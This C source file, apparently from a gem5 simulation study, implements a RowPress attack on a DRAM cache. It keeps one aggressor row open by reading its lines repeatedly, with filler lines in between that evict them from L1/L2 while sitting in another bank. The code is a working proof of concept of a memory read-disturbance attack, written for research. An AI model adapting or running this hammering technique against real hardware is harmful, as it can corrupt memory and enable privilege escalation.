/*
 * rp_attack.c — RowPress eviction-set attack on a DRAM cache (NDC or
 * Alloy), driven by a discovered page/offset list (see rp_discover.py, R3).
 *
 * Method (mirrors mk_ref's rowpress.c, but takes its page list from
 * discovery instead of hardcoding it): keep ONE DRAM-cache row open by
 * reading its lines over and over; between reads, read "filler" lines that
 * share the aggressor lines' L1/L2 sets (so they evict the aggressor out
 * to the DRAM cache) but live in a DIFFERENT DRAM bank (so they do NOT
 * close the aggressor row). gem5's open_adaptive policy then leaves the
 * aggressor row open until refresh closes it.
 *
 *   rp_attack <npages> discover
 *       allocate the buffer, touch every page in order, print VADDRs, exit.
 *       Run under --debug-flags=MMU,RowPressMap to learn the mapping.
 *
 *   rp_attack <npages> attack <aggr_page> <off0,off1,...> <fp0,fp1,...|none>
 *             <passes>
 *       hammer: each pass reads the aggressor's lines (its page at the given
 *       offsets) then the same offsets of each filler page.
 *
 * The buffer layout is identical in both modes, so the page indices from a
 * discover run are valid for the matching attack run. Reads go through a
 * volatile pointer so -O2 cannot hoist the loop-invariant loads.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define PAGE 4096

static int
parse_list(char *s, int *out, int max)
{
    if (!strcmp(s, "none"))
        return 0;
    int n = 0;
    for (char *t = strtok(s, ","); t && n < max; t = strtok(NULL, ","))
        out[n++] = atoi(t);
    return n;
}

int
main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <npages> discover | %s <npages> attack "
                "<aggr_page> <offs> <fillers|none> <passes>\n",
                argv[0], argv[0]);
        return 1;
    }
    long npages = atol(argv[1]);
    const char *mode = argv[2];

    char *buf = aligned_alloc(PAGE, (size_t)npages * PAGE);
    if (!buf) { fprintf(stderr, "alloc failed\n"); return 1; }
    volatile unsigned char *vbuf = (volatile unsigned char *)buf;

    /* touch every page in order so SE assigns contiguous frames (the
     * discovery and the attack then see the same layout) */
    for (long p = 0; p < npages; p++)
        buf[(size_t)p * PAGE] = (unsigned char)(p == 0 ? 0xAA : 0xBB);
    printf("VADDR buf=%p\n", (void *)buf);

    if (!strcmp(mode, "discover")) {
        printf("rp_attack discover npages=%ld\n", npages);
        return 0;
    }
    if (strcmp(mode, "attack") || argc < 7) {
        fprintf(stderr, "attack needs <aggr_page> <offs> <fillers> <passes>\n");
        return 1;
    }
    int aggr_page = atoi(argv[3]);
    int offs[64];
    int noffs = parse_list(argv[4], offs, 64);
    int fillers[64];
    int nfill = parse_list(argv[5], fillers, 64);
    long passes = atol(argv[6]);

    /* make the aggressor and filler lines dirty up front (so they are real
     * cache lines), without touching other pages during the hammer */
    for (int k = 0; k < noffs; k++)
        buf[(size_t)aggr_page * PAGE + offs[k]] = 0xAA;
    for (int f = 0; f < nfill; f++)
        for (int k = 0; k < noffs; k++)
            buf[(size_t)fillers[f] * PAGE + offs[k]] = 0xCC;

    volatile uint64_t sink = 0;
    for (long pass = 0; pass < passes; pass++) {
        for (int k = 0; k < noffs; k++) {
            /* aggressor line (keeps its row open / re-opens it) */
            sink += vbuf[(size_t)aggr_page * PAGE + offs[k]];
            /* filler lines at the same offset evict it from L1/L2 */
            for (int f = 0; f < nfill; f++)
                sink += vbuf[(size_t)fillers[f] * PAGE + offs[k]];
        }
    }
    printf("rp_attack attack aggr_page=%d offs=%d fillers=%d passes=%ld "
           "sink=%llu\n", aggr_page, noffs, nfill, passes,
           (unsigned long long)sink);
    return 0;
}
